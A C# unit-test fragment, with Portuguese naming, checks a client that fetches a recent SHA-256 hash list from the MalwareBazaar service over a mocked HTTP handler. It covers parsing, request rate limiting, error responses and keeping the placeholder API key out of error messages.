    // ---------- MalwareBazaar (HTTP simulado) ----------
    private sealed class HandlerFixo(HttpStatusCode codigo, string corpo) : HttpMessageHandler
    {
        public Uri? Pedido { get; private set; }

        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken cancellationToken)
        {
            Pedido = request.RequestUri;
            return Task.FromResult(new HttpResponseMessage(codigo) { Content = new StringContent(corpo) });
        }
    }

    [Fact]
    public async Task Cliente_malwarebazaar_trata_respostas_e_intervalo()
    {
        var h = Convert.ToHexStringLower(SHA256.HashData("z"u8));
        var agora = DateTimeOffset.UtcNow;
        using var ok = new HandlerFixo(HttpStatusCode.OK, $"\"first_seen_utc\",\"sha256_hash\"\n\"2026-11-26\",\"{h}\"\n");
        using (var c = new ClienteMalwareBazaar(ok))
        {
            var r = await c.BaixarRecentesAsync("CHAVE-SECRETA", null, agora, CancellationToken.None);
            Assert.True(r.Sucesso, r.Mensagem);
            Assert.Equal(1, r.Lista!.LinhasValidas);
            Assert.Contains("/CHAVE-SECRETA/recent.csv", ok.Pedido!.AbsolutePath, StringComparison.Ordinal);
            var cedo = await c.BaixarRecentesAsync("CHAVE-SECRETA", agora.AddHours(-1), agora, CancellationToken.None);
            Assert.False(cedo.Sucesso);
        }

        using var negado = new HandlerFixo(HttpStatusCode.Unauthorized, "no");
        using var limite = new HandlerFixo(HttpStatusCode.TooManyRequests, "no");
        using var html = new HandlerFixo(HttpStatusCode.OK, "<html>login</html>");
        foreach (var (hd, trecho) in new[] { (negado, "401"), (limite, "429"), (html, "Nenhum SHA-256") })
        {
            using var c = new ClienteMalwareBazaar(hd);
            var r = await c.BaixarRecentesAsync("CHAVE-SECRETA", null, agora, CancellationToken.None);
            Assert.False(r.Sucesso);
            Assert.Contains(trecho, r.Mensagem, StringComparison.Ordinal);
            Assert.DoesNotContain("CHAVE-SECRETA", r.Mensagem, StringComparison.Ordinal);
        }
    }
}
